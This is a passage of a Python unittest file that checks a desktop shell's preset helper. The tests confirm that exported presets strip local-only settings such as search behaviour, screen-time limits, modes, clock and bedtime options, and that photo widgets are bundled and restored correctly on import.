                    "panelWidth": 880,
                    "panelBodyHeight": 440
                }
            }
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), self.home_dir)
        search = sanitized.get("search", {})

        # Blacklisted behavioral items MUST NOT survive
        self.assertNotIn("frecency", search)
        self.assertNotIn("frecencyData", search)
        self.assertNotIn("sectionOrder", search)
        self.assertNotIn("modules", search)
        self.assertNotIn("prefix", search)
        self.assertNotIn("keybindings", search)
        self.assertNotIn("typingTest", search)
        self.assertNotIn("fileSearchDirectory", search)
        self.assertNotIn("fileSearch", search)
        self.assertNotIn("browserSites", search)
        self.assertNotIn("typoTolerance", search)
        self.assertNotIn("suggestions", search)
        self.assertNotIn("engineBaseUrl", search)
        self.assertNotIn("nowPlaying", search)
        self.assertNotIn("showNowPlayingBubble", search)

        # Overview search appearance MUST be preserved
        self.assertEqual(search["positionStyle"], "center")
        self.assertEqual(search["centerVerticalRatio"], 0.28)
        self.assertEqual(search["baseWidth"], 640)
        self.assertEqual(search["baseHeight"], 540)
        self.assertEqual(search["connectStyle"], "connect")
        self.assertTrue(search["bestMatch"]["enable"])
        self.assertEqual(search["bestMatch"]["secondaryActions"], 4)
        self.assertTrue(search["bestMatch"]["uniformList"])
        self.assertTrue(search["appearance"]["accentPanels"])
        self.assertEqual(search["appearance"]["accentStrength"], 0.15)
        self.assertTrue(search["appearance"]["showKeyHints"])
        self.assertFalse(search["appearance"]["showKeyHintBar"])
        self.assertEqual(search["appearance"]["panelWidth"], 880)
        self.assertEqual(search["appearance"]["panelBodyHeight"], 440)

    def test_search_launcher_preferences_preserved_on_merge(self):
        """Ensure merge() preserves local search launcher preferences while applying search appearance."""
        preset_data = {
            "appearance": {"palette": "catppuccin"},
            "search": {
                # Foreign preset trying to impose search behavior
                "frecency": False,
                "sectionOrder": [{"id": "files"}],
                "modules": {"clipboard": False, "bluetooth": False},
                "prefix": {"app": "!!!"},
                # Foreign preset overview search appearance
                "positionStyle": "center",
                "centerVerticalRatio": 0.25,
                "bestMatch": {"enable": True, "secondaryActions": 2, "uniformList": False},
                "baseWidth": 700,
                "baseHeight": 560
            }
        }
        local_user_config = {
            "appearance": {"palette": "nord"},
            "search": {
                # User's existing preferred search launcher configuration
                "frecency": True,
                "sectionOrder": [{"id": "suggested"}, {"id": "apps"}],
                "modules": {"clipboard": True, "bluetooth": True, "webSearch": True},
                "prefix": {"app": "~"},
                "positionStyle": "default",
                "baseWidth": 580
            }
        }

        with tempfile.TemporaryDirectory() as tmp_dir:
            preset_file = os.path.join(tmp_dir, "preset.json")
            config_file = os.path.join(tmp_dir, "config.json")
            with open(preset_file, "w", encoding="utf-8") as f:
                json.dump(preset_data, f)
            with open(config_file, "w", encoding="utf-8") as f:
                json.dump(local_user_config, f)

            # Test merge()
            presets_helper.merge(preset_file, config_file, config_file)
            with open(config_file, "r", encoding="utf-8") as f:
                merged = json.load(f)

            # User's launcher preferences MUST be preserved
            self.assertTrue(merged["search"]["frecency"])
            self.assertEqual(merged["search"]["sectionOrder"], [{"id": "suggested"}, {"id": "apps"}])
            self.assertTrue(merged["search"]["modules"]["clipboard"])
            self.assertTrue(merged["search"]["modules"]["bluetooth"])
            self.assertEqual(merged["search"]["prefix"]["app"], "~")

            # Preset appearance MUST be applied
            self.assertEqual(merged["search"]["positionStyle"], "center")
            self.assertEqual(merged["search"]["centerVerticalRatio"], 0.25)
            self.assertTrue(merged["search"]["bestMatch"]["enable"])
            self.assertEqual(merged["search"]["bestMatch"]["secondaryActions"], 2)
            self.assertEqual(merged["search"]["baseWidth"], 700)
            self.assertEqual(merged["search"]["baseHeight"], 560)


def merge_preset_into_config(preset, local_config):
    """Apply `preset` onto `local_config` with presets_helper.merge() and return the result."""
    with tempfile.TemporaryDirectory() as tmp_dir:
        preset_file = os.path.join(tmp_dir, "preset.json")
        config_file = os.path.join(tmp_dir, "config.json")
        with open(preset_file, "w", encoding="utf-8") as f:
            json.dump(preset, f)
        with open(config_file, "w", encoding="utf-8") as f:
            json.dump(local_config, f)
        presets_helper.merge(preset_file, config_file, config_file)
        with open(config_file, "r", encoding="utf-8") as f:
            return json.load(f)


class TestIiToolsStaysLocal(unittest.TestCase):
    """iiTools settings (ports, Tailscale away-from-home, web setup, toggles) stay local."""

    def test_ii_tools_blacklisted_on_export(self):
        input_data = {
            "appearance": {"palette": "vynx"},
            "iiTools": {
                "enable": True,
                "port": 47210,
                "tailscale": {"enable": True},
                "web": {"enable": True, "name": "my-pc"},
            },
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), "/home/testuser")
        self.assertNotIn("iiTools", sanitized)
        self.assertEqual(sanitized["appearance"]["palette"], "vynx")

    def test_preset_ii_tools_does_not_overwrite_local(self):
        preset = {
            "appearance": {"palette": "nord"},
            "iiTools": {
                "enable": True,
                "tailscale": {"enable": False},
                "web": {"enable": False, "name": "other-pc"},
            },
        }
        local_config = {
            "appearance": {"palette": "vynx"},
            "iiTools": {
                "enable": True,
                "tailscale": {"enable": True},
                "web": {"enable": True, "name": "my-pc"},
            },
        }
        merged = merge_preset_into_config(preset, local_config)
        self.assertEqual(merged["appearance"]["palette"], "nord")
        self.assertTrue(merged["iiTools"]["tailscale"]["enable"])
        self.assertEqual(merged["iiTools"]["web"]["name"], "my-pc")


class TestScreenTimeStaysLocal(unittest.TestCase):
    """Daily limits and the usage tracker never leave a machine in a preset, nor overwrite the importer's."""

    LIMIT = {
        "id": "abc123", "kind": "app", "name": "", "keys": ["org.vinegarhq.Sober"],
        "minutes": 60, "days": [True] * 7, "enabled": True, "strict": False,
    }

    def test_screen_time_and_app_stats_blacklisted_on_export(self):
        input_data = {
            "appearance": {"palette": "vynx"},
            "screenTime": {"enable": True, "limits": [self.LIMIT]},
            "appStats": {"enable": False, "idleTimeoutSec": 0},
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), "/home/testuser")
        self.assertNotIn("screenTime", sanitized)
        self.assertNotIn("appStats", sanitized)
        self.assertEqual(sanitized["appearance"]["palette"], "vynx")

    def test_preset_limits_and_tracker_are_not_imported(self):
        preset = {
            "appearance": {"palette": "nord"},
            "screenTime": {"enable": True, "limits": [self.LIMIT]},
            "appStats": {"enable": False},
        }
        local_config = {
            "appearance": {"palette": "vynx"},
            "screenTime": {"enable": True, "limits": []},
            "appStats": {"enable": True, "idleTimeoutSec": 300},
        }
        merged = merge_preset_into_config(preset, local_config)
        self.assertEqual(merged["appearance"]["palette"], "nord")
        self.assertEqual(merged["screenTime"]["limits"], [])
        self.assertTrue(merged["appStats"]["enable"])
        self.assertEqual(merged["appStats"]["idleTimeoutSec"], 300)

    def test_preset_cannot_add_limits_to_a_config_without_them(self):
        preset = {"screenTime": {"enable": True, "limits": [self.LIMIT]}}
        merged = merge_preset_into_config(preset, {"appearance": {"palette": "vynx"}})
        self.assertNotIn("screenTime", merged)

    def test_restore_local_only_hands_back_screen_time(self):
        # The risk scan merges without the sanitizer, so this path has to hold on its own.
        current = {"screenTime": {"enable": True, "limits": []}, "appStats": {"enable": True}}
        merged = {"screenTime": {"enable": True, "limits": [self.LIMIT]}, "appStats": {"enable": False}}
        presets_helper.restore_local_only(merged, current)
        self.assertEqual(merged["screenTime"], current["screenTime"])
        self.assertEqual(merged["appStats"], current["appStats"])


class TestModesStayLocal(unittest.TestCase):
    """Modes & Routines never leave a machine in a preset, nor overwrite the importer's."""

    MODE = {"id": "focus", "name": "Focus", "actions": [{"type": "dnd", "value": True}]}

    def test_modes_blacklisted_on_export(self):
        input_data = {
            "appearance": {"palette": "vynx"},
            "modes": {"enable": True, "modes": [self.MODE], "routines": []},
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), "/home/testuser")
        self.assertNotIn("modes", sanitized)
        self.assertEqual(sanitized["appearance"]["palette"], "vynx")

    def test_preset_modes_are_not_imported(self):
        preset = {
            "appearance": {"palette": "nord"},
            "modes": {"enable": False, "modes": [self.MODE], "routines": [self.MODE]},
        }
        local_config = {
            "appearance": {"palette": "vynx"},
            "modes": {"enable": True, "modes": [], "routines": []},
        }
        merged = merge_preset_into_config(preset, local_config)
        self.assertEqual(merged["appearance"]["palette"], "nord")
        self.assertTrue(merged["modes"]["enable"])
        self.assertEqual(merged["modes"]["modes"], [])
        self.assertEqual(merged["modes"]["routines"], [])

    def test_preset_cannot_add_modes_to_a_config_without_them(self):
        preset = {"modes": {"enable": True, "modes": [self.MODE]}}
        merged = merge_preset_into_config(preset, {"appearance": {"palette": "vynx"}})
        self.assertNotIn("modes", merged)

    def test_restore_local_only_hands_back_modes(self):
        # The risk scan merges without the sanitizer, so this path has to hold on its own.
        current = {"modes": {"enable": True, "modes": []}}
        merged = {"modes": {"enable": False, "modes": [self.MODE]}}
        presets_helper.restore_local_only(merged, current)
        self.assertEqual(merged["modes"], current["modes"])


class TestWorkspaceHomesStayLocal(unittest.TestCase):
    """Home workspaces never leave a machine in a preset, nor overwrite the importer's."""

    HOME = {"apps": [{"name": "Discord", "icon": "discord", "windowClass": "discord"}],
            "slot": 1, "screen": "", "modes": [], "enabled": True}

    def test_homes_stripped_on_export(self):
        data = {"bar": {"workspaces": {"shown": 10, "homes": [self.HOME]}}}
        sanitized = presets_helper.sanitize_data(copy.deepcopy(data), "/home/testuser")
        self.assertNotIn("homes", sanitized["bar"]["workspaces"])
        self.assertEqual(sanitized["bar"]["workspaces"]["shown"], 10)

    def test_restore_local_only_hands_back_homes(self):
        current = {"bar": {"workspaces": {"homes": []}}}
        merged = {"bar": {"workspaces": {"homes": [self.HOME]}}}
        presets_helper.restore_local_only(merged, current)
        self.assertEqual(merged["bar"]["workspaces"]["homes"], [])


class TestClockAndIntrusiveModeStayLocal(unittest.TestCase):
    """The Clock app, bedtime (and intrusive mode), alarms, timers, pomodoro, reminders and world clocks never travel in a preset."""

    CLOCK_APP = {
        "enable": True,
        "startTab": "bedtime",
        "showTimetableEvents": False,
        "timetableLeadMinutes": 30,
        "timetableLookaheadDays": 5,
        "analogWorldClock": False,
        "showSecondsInApp": False,
        "bedtime": {
            "enable": True,
            "time": "22:00",
            "days": [True, True, True, True, True, False, False],
            "windDownMinutes": 45,
            "remindEveryMinutes": 10,
            "nightEndsHour": 6,
            "intrusive": True,
            "snoozeMinutes": 5,
            "maxSnoozes": 3,
            "shutdownGraceSeconds": 30,
        },
        "phoneAlarm": {
            "enable": False,
            "pollMinutes": 15,
            "clockApps": ["com.google.android.deskclock"],
            "ignorePackages": [],
        },
        "reminders": {
            "defaultAlert": "strong",
            "allDayTime": "08:00",
            "snoozeMinutes": 10,
            "autoSilenceMinutes": 2,
            "catchUpMinutes": 20,
            "wakeFromSuspend": True,
            "alertBackgroundColor": "#ff0000",
            "alertBackgroundImage": "/home/author/bg.png",
            "alertSound": True,
            "autoDeleteCompletedDays": 7,
            "trashDays": 14,
            "sortBy": "name",
            "pinImportant": False,
            "showCompleted": True,
            "view": "list",
            "categoriesExpanded": False,
            "showTemplates": False,
            "defaultCategory": "work",
            "showInTimetable": False,
            "todoSync": {"enable": True, "intervalMinutes": 5},
        },
    }

    TIME = {
        "format": "h:mm ap",
        "secondsFormat": "ss",
        "shortDateFormat": "MM/dd",
        "longDateFormat": "yyyy-MM-dd",
        "dateWithYearFormat": "yyyy-MM-dd",
        "dateFormat": "ddd, MMM d",
        "firstDayOfWeek": 0,
        "secondPrecision": True,
        "worldClocks": [{"city": "Tokyo", "tz": "Asia/Tokyo"}],
        "pomodoro": {
            "focus": 3000,
            "breakTime": 600,
            "longBreak": 1800,
            "cyclesBeforeLongBreak": 2,
            "notify": False,
        },
        "timer": {
            "notify": False,
            "presets": [120, 600],
        },
        "alarms": {
            "useFullscreenPopup": True,
            "showAnalogClock": False,
            "showWorldClocks": False,
            "showAlarmsSection": False,
            "snoozeMinutes": 5,
            "autoSilenceMinutes": 0,
            "catchUpMinutes": 30,
            "wakeFromSuspend": False,
            "wakeLeadSeconds": 120,
            "upcomingMinutes": 120,
            "showUpcoming": False,
        },
    }

    def test_clock_and_intrusive_mode_blacklisted_on_export(self):
        input_data = {
            "appearance": {"palette": "vynx"},
            "clockApp": copy.deepcopy(self.CLOCK_APP),
            "time": copy.deepcopy(self.TIME),
        }
        sanitized = presets_helper.sanitize_data(copy.deepcopy(input_data), "/home/testuser")
        self.assertNotIn("clockApp", sanitized)
        self.assertNotIn("time", sanitized)
        self.assertEqual(sanitized["appearance"]["palette"], "vynx")

    def test_preset_clock_and_intrusive_mode_are_not_imported_or_merged(self):
        preset = {
            "appearance": {"palette": "nord"},
            "clockApp": copy.deepcopy(self.CLOCK_APP),
            "time": copy.deepcopy(self.TIME),
        }
        local_config = {
            "appearance": {"palette": "vynx"},
            "clockApp": {
                "enable": True,
                "bedtime": {
                    "enable": False,
                    "time": "23:30",
                    "intrusive": False,
                    "maxSnoozes": 3,
                    "shutdownGraceSeconds": 30,
                },
            },
            "time": {
                "format": "hh:mm",
                "firstDayOfWeek": 6,
                "worldClocks": [],
                "alarms": {"useFullscreenPopup": False, "wakeFromSuspend": True},
            },
        }
        merged = merge_preset_into_config(preset, local_config)
        self.assertEqual(merged["appearance"]["palette"], "nord")
        self.assertFalse(merged["clockApp"]["bedtime"]["enable"])
        self.assertFalse(merged["clockApp"]["bedtime"]["intrusive"])
        self.assertEqual(merged["clockApp"]["bedtime"]["time"], "23:30")
        self.assertNotIn("reminders", merged["clockApp"])
        self.assertEqual(merged["time"]["format"], "hh:mm")
        self.assertEqual(merged["time"]["firstDayOfWeek"], 6)
        self.assertEqual(merged["time"]["worldClocks"], [])
        self.assertFalse(merged["time"]["alarms"]["useFullscreenPopup"])
        self.assertTrue(merged["time"]["alarms"]["wakeFromSuspend"])

    def test_preset_cannot_add_clock_or_intrusive_mode_to_a_config_without_them(self):
        preset = {
            "clockApp": copy.deepcopy(self.CLOCK_APP),
            "time": copy.deepcopy(self.TIME),
        }
        merged = merge_preset_into_config(preset, {"appearance": {"palette": "vynx"}})
        self.assertNotIn("clockApp", merged)
        self.assertNotIn("time", merged)

    def test_restore_local_only_hands_back_clock_and_time(self):
        current = {
            "clockApp": {"bedtime": {"enable": False, "intrusive": False}},
            "time": {"format": "hh:mm"},
        }
        merged = {
            "clockApp": copy.deepcopy(self.CLOCK_APP),
            "time": copy.deepcopy(self.TIME),
        }
        presets_helper.restore_local_only(merged, current)
        self.assertEqual(merged["clockApp"], current["clockApp"])
        self.assertEqual(merged["time"], current["time"])


class TestDesktopPhotoWidgetsPresetExport(unittest.TestCase):
    """Contracts and integration tests for desktop photo widgets in presets."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.home = self.tmp.name
        self.old_home = os.environ.get("HOME")
        os.environ["HOME"] = self.home
        def restore_home():
            if self.old_home is not None:
                os.environ["HOME"] = self.old_home
            else:
                os.environ.pop("HOME", None)
        self.addCleanup(restore_home)

        self.pics_dir = os.path.join(self.home, "Pictures")
        self.presets_dir = os.path.join(self.home, "presets")
        os.makedirs(self.pics_dir, exist_ok=True)
        os.makedirs(self.presets_dir, exist_ok=True)

        self.img1 = os.path.join(self.pics_dir, "cat.png")
        self.img2 = os.path.join(self.pics_dir, "dog.jpg")
        with open(self.img1, "wb") as f:
            f.write(b"PNG_CAT_DATA")
        with open(self.img2, "wb") as f:
            f.write(b"JPG_DOG_DATA")

    def test_portable_photo_widgets_assignment(self):
        data = {
            "background": {
                "activeWidgets": [
                    {"id": "w1", "widgetId": "photo", "imagePath": self.img1},
                    {"id": "w2", "widgetId": "photo_1x1", "imagePath": self.img2},
                    {"id": "w3", "widgetId": "photo", "imagePath": self.img1},  # Duplicate image
                    {"id": "w4", "widgetId": "clock"},
                ],
                "widgets": {
                    "photo_pill_2x1": {"imagePath": self.img2},
                    "clock": {"showSeconds": True},
                }
            }
        }
        presets_helper.portable_photo_widgets(data)
        active = data["background"]["activeWidgets"]
        self.assertEqual(active[0]["asset"], "photo0")
        self.assertEqual(active[1]["asset"], "photo1")
        # Duplicate image reuses photo0
        self.assertEqual(active[2]["asset"], "photo0")
        self.assertNotIn("asset", active[3])

        widgets = data["background"]["widgets"]
        # photo_pill_2x1 reuses photo1 because it points to img2
        self.assertEqual(widgets["photo_pill_2x1"]["asset"], "photo1")
        self.assertNotIn("asset", widgets["clock"])

    def test_bundle_photos_copies_images_to_presets_dir(self):
        preset_name = "MyPreset"
        preset_file = os.path.join(self.presets_dir, f"{preset_name}.json")
        data = {
            "background": {
                "activeWidgets": [
                    {"id": "w1", "widgetId": "photo", "imagePath": self.img1, "asset": "photo0"},
                ],
                "widgets": {
                    "photo_pill_2x1": {"imagePath": self.img2, "asset": "photo1"},
                }
            }
        }
        with open(preset_file, "w", encoding="utf-8") as f:
            json.dump(data, f)

        presets_helper.bundle_photos(preset_file, self.presets_dir, preset_name)

        bundled = presets_helper.photo_asset_files(self.presets_dir, preset_name)
        self.assertIn("photo0", bundled)
        self.assertIn("photo1", bundled)
        self.assertTrue(os.path.isfile(bundled["photo0"]))
        self.assertTrue(os.path.isfile(bundled["photo1"]))
        with open(bundled["photo0"], "rb") as f:
            self.assertEqual(f.read(), b"PNG_CAT_DATA")
        with open(bundled["photo1"], "rb") as f:
            self.assertEqual(f.read(), b"JPG_DOG_DATA")

    def test_export_photos_stages_files_into_destination(self):
        preset_name = "MyPreset"
        export_dir = os.path.join(self.home, "export_tmp")
        os.makedirs(export_dir, exist_ok=True)
        config_file = os.path.join(export_dir, "config.json")

        data = {
            "background": {
                "activeWidgets": [
                    {"id": "w1", "widgetId": "photo", "imagePath": self.img1, "asset": "photo0"},
                    {"id": "w2", "widgetId": "photo_plain_2x1", "imagePath": self.img2, "asset": "photo1"},
                ]
            }
        }
        with open(config_file, "w", encoding="utf-8") as f:
            json.dump(data, f)

        presets_helper.export_photos(config_file, export_dir, self.presets_dir, preset_name)

        p0 = os.path.join(export_dir, "photo0.png")
        p1 = os.path.join(export_dir, "photo1.jpg")
        self.assertTrue(os.path.isfile(p0))
        self.assertTrue(os.path.isfile(p1))
        with open(p0, "rb") as f:
            self.assertEqual(f.read(), b"PNG_CAT_DATA")
        with open(p1, "rb") as f:
            self.assertEqual(f.read(), b"JPG_DOG_DATA")

    def test_resolve_photo_assets_on_merge(self):
        preset_name = "AlienTheme"
        # Bundle a photo under presets_dir
        bundled_photo = os.path.join(self.presets_dir, f"{preset_name}_photo0.png")
        with open(bundled_photo, "wb") as f:
            f.write(b"ALIEN_PHOTO")

        preset = {
            "background": {
                "activeWidgets": [
                    {"id": "inst_x", "widgetId": "photo", "imagePath": "/author/disk/old.png", "asset": "photo0"},
                ]
            }
        }
        current = {
            "background": {
                "activeWidgets": []
            }
        }
        merged = copy.deepcopy(preset)
        presets_helper.resolve_photo_assets(merged, preset, current, self.presets_dir, preset_name)

        resolved_path = merged["background"]["activeWidgets"][0]["imagePath"]
        self.assertEqual(resolved_path, bundled_photo)
        self.assertTrue(os.path.isfile(resolved_path))

    def test_full_roundtrip_save_export_import_merge(self):
        # 1. Author config has a photo widget
        author_config = {
            "background": {
                "activeWidgets": [
                    {"id": "pw1", "widgetId": "photo_plain_2x1", "imagePath": self.img1, "x": 100, "y": 200}
                ]
            }
        }

        # 2. Save snapshot & bundle
        preset_name = "TestPreset"
        preset_file = os.path.join(self.presets_dir, f"{preset_name}.json")
        author_config = presets_helper.sanitize_data(author_config, self.home, snapshot=True)
        with open(preset_file, "w", encoding="utf-8") as f:
            json.dump(author_config, f)
        presets_helper.bundle_photos(preset_file, self.presets_dir, preset_name)

        # Verify bundled next to preset
        bundled_files = presets_helper.photo_asset_files(self.presets_dir, preset_name)
        self.assertIn("photo0", bundled_files)

        # 3. Export to temp staging directory (simulating export to zip)
        export_tmp = os.path.join(self.home, "export_tmp")
        os.makedirs(export_tmp, exist_ok=True)
        exported_config = os.path.join(export_tmp, "config.json")
        presets_helper.sanitize(preset_file, exported_config)
        presets_helper.export_photos(exported_config, export_tmp, self.presets_dir, preset_name)

        self.assertTrue(os.path.isfile(os.path.join(export_tmp, "photo0.png")))

        # 4. Import on a different machine (simulated)
        importer_presets = os.path.join(self.home, "importer_presets")
        os.makedirs(importer_presets, exist_ok=True)
        # Unpack exported zip: config.json -> importer preset, photo0.png -> {name}_photo0.png
        shutil.copy2(os.path.join(export_tmp, "photo0.png"),
                     os.path.join(importer_presets, f"{preset_name}_photo0.png"))
        presets_helper.sanitize(exported_config, os.path.join(importer_presets, f"{preset_name}.json"))

        # 5. Merge on importer machine
        importer_config_file = os.path.join(self.home, "importer_config.json")
        importer_base = {"background": {"activeWidgets": []}}
        with open(importer_config_file, "w", encoding="utf-8") as f:
            json.dump(importer_base, f)

        presets_helper.merge(os.path.join(importer_presets, f"{preset_name}.json"),
                             importer_config_file,
                             importer_config_file,
                             importer_presets,
                             preset_name)

        with open(importer_config_file, "r", encoding="utf-8") as f:
            final_config = json.load(f)

        imported_widget = final_config["background"]["activeWidgets"][0]
        expected_photo_path = os.path.join(importer_presets, f"{preset_name}_photo0.png")
        self.assertEqual(imported_widget["imagePath"], expected_photo_path)
        self.assertTrue(os.path.isfile(imported_widget["imagePath"]))
        with open(imported_widget["imagePath"], "rb") as f:
            self.assertEqual(f.read(), b"PNG_CAT_DATA")


if __name__ == "__main__":
    unittest.main()

